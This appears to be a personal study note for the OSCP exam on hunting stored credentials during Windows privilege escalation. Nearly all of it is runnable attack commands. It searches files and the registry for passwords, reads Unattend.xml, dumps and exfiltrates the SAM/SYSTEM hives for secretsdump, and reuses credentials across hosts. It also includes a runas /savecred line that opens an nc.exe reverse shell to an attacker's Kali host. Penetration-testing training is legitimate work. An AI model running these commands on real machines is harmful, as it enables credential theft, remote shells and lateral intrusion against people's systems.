---
tags: [oscp, privesc, windows, credentials]
aliases: [Windows Stored Credentials, cmdkey, Unattend.xml, runas savecred]
---

# :LiKey: Windows Credential Hunting

Back to [[00 - Windows PrivEsc MOC]]

Often the escalation *is* a found password. Hunt credentials relentlessly, then reuse them (RDP/WinRM/runas). Cracking/PtH → [[00 - Password Attacks MOC|Password Attacks]].

## Filesystem search

```cmd
:: Keyword sweep
findstr /si password *.txt *.ini *.config *.xml *.xls *.docx

findstr /spin "password" *.*

dir /s /b *pass* *cred* *vnc* *.kdbx *.config 2>nul

:: PowerShell recursive
Get-ChildItem -Path C:\ -Include *.txt,*.ini,*.config,*.xml -Recurse -ErrorAction SilentlyContinue | Select-String -Pattern "password"
```

### High-value files
```cmd
type C:\Windows\Panther\Unattend.xml

type C:\Windows\Panther\Unattended.xml

type C:\Windows\System32\sysprep\sysprep.xml

type C:\Windows\System32\sysprep\sysprep.inf

type C:\unattend.xml

:: web app configs
type C:\inetpub\wwwroot\web.config

dir /s web.config

:: common app creds
:: KeePass → [[06 - SSH Keys and Protected Files]]
dir /s /b *.kdbx
```
> [!tip] `Unattend.xml` / `sysprep.xml` often contain a **Base64-encoded** local admin password. Decode it: `echo <b64> | base64 -d` on Kali.

## Registry stored credentials

```cmd
:: Autologon (plaintext!)
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword

reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"

:: Generic sweep
reg query HKLM /f password /t REG_SZ /s

reg query HKCU /f password /t REG_SZ /s

:: VNC
reg query "HKCU\Software\ORL\WinVNC3\Password"

:: Putty sessions
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s

:: SNMP
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
```

## Saved credentials → runas

```cmd
:: are there stored creds?
cmdkey /list

:: If yes, run commands as that user WITHOUT knowing the password:
runas /savecred /user:ADMIN "C:\tools\nc.exe <KALI> 443 -e cmd.exe"

runas /savecred /user:administrator "cmd /c whoami > C:\temp\who.txt"
```

## PowerShell history & transcripts

```powershell
type %APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

Get-Content (Get-PSReadlineOption).HistorySavePath
```

## Credential Manager / DPAPI

```cmd
:: Vaults (sometimes reveals web/app creds)
vaultcmd /list

vaultcmd /listcreds:"Windows Credentials" /all
```
mimikatz can decrypt DPAPI-protected creds with the right keys (advanced).

## SAM / SYSTEM extraction (local hashes)

If you can read the hives (admin, or `SeBackupPrivilege`):
```cmd
reg save hklm\sam  C:\Temp\sam

reg save hklm\system C:\Temp\system
```
Exfil, then on Kali:
```bash
secretsdump.py -sam sam -system system LOCAL
```
Feed hashes to cracking / pass-the-hash → [[00 - Password Attacks MOC|Password Attacks]] + [[05 - Windows Credentials and Hashes|Windows Credentials & Hashes]].

## Database / app config creds

```cmd
:: MySQL / web app
dir /s /b wp-config.php web.config *.env appsettings.json

type wp-config.php
```
> [!tip] DB creds frequently == local user password (reuse). Also check running services' config dirs under `C:\Program Files\<app>`.

## :LiTriangleAlert: Common errors & fixes

> [!bug] `runas /savecred` → `1326` (logon failure) or prompts for a password
> The cred isn't actually saved for that user, or `cmdkey /list` showed a different target. Confirm with `cmdkey /list`; the `/user:` must match exactly. If it prompts, you don't have the saved cred — find the plaintext another way.

> [!bug] Found creds but `evil-winrm` fails (`WinRM::WinRMAuthorizationError` / port closed)
> - WinRM (5985) may be closed → try RDP (3389) or SMB (`psexec.py`).
> - User may not be in `Remote Management Users` → try RDP or `runas` locally.
> - Wrong domain/local qualifier → try `.\user` (local) vs `DOMAIN\user`.

> [!bug] Unattend.xml password is Base64 but doesn't decode to anything sensible
> It may be the literal string `Password` appended before encoding — decode and strip. Also check `AdministratorPassword` vs `AutoLogon` blocks; some are already plaintext.

> [!bug] `reg save hklm\sam` → Access denied
> You're not admin / lack `SeBackupPrivilege`. If you have SeBackup, enable it first ([[03 - Token Privileges Overview]]); otherwise you can't read SAM yet.

> [!bug] Hashes dumped but won't crack
> Confirm you passed **both** SAM and SYSTEM to `secretsdump.py`. Try **pass-the-hash** instead of cracking ([[05 - Windows Credentials and Hashes|Windows Credentials & Hashes]]).

## :LiRepeat: Always reuse

> [!abstract] Found a password?
> Try it with `runas`, RDP (`xfreerdp /u: /p: /v:`), `evil-winrm`, `psexec`, and against every other user/host. Credential reuse closes most exam boxes — see [[99 - Windows PrivEsc Playbook]].

Next → [[05 - Scheduled Tasks Startup and Kernel]].
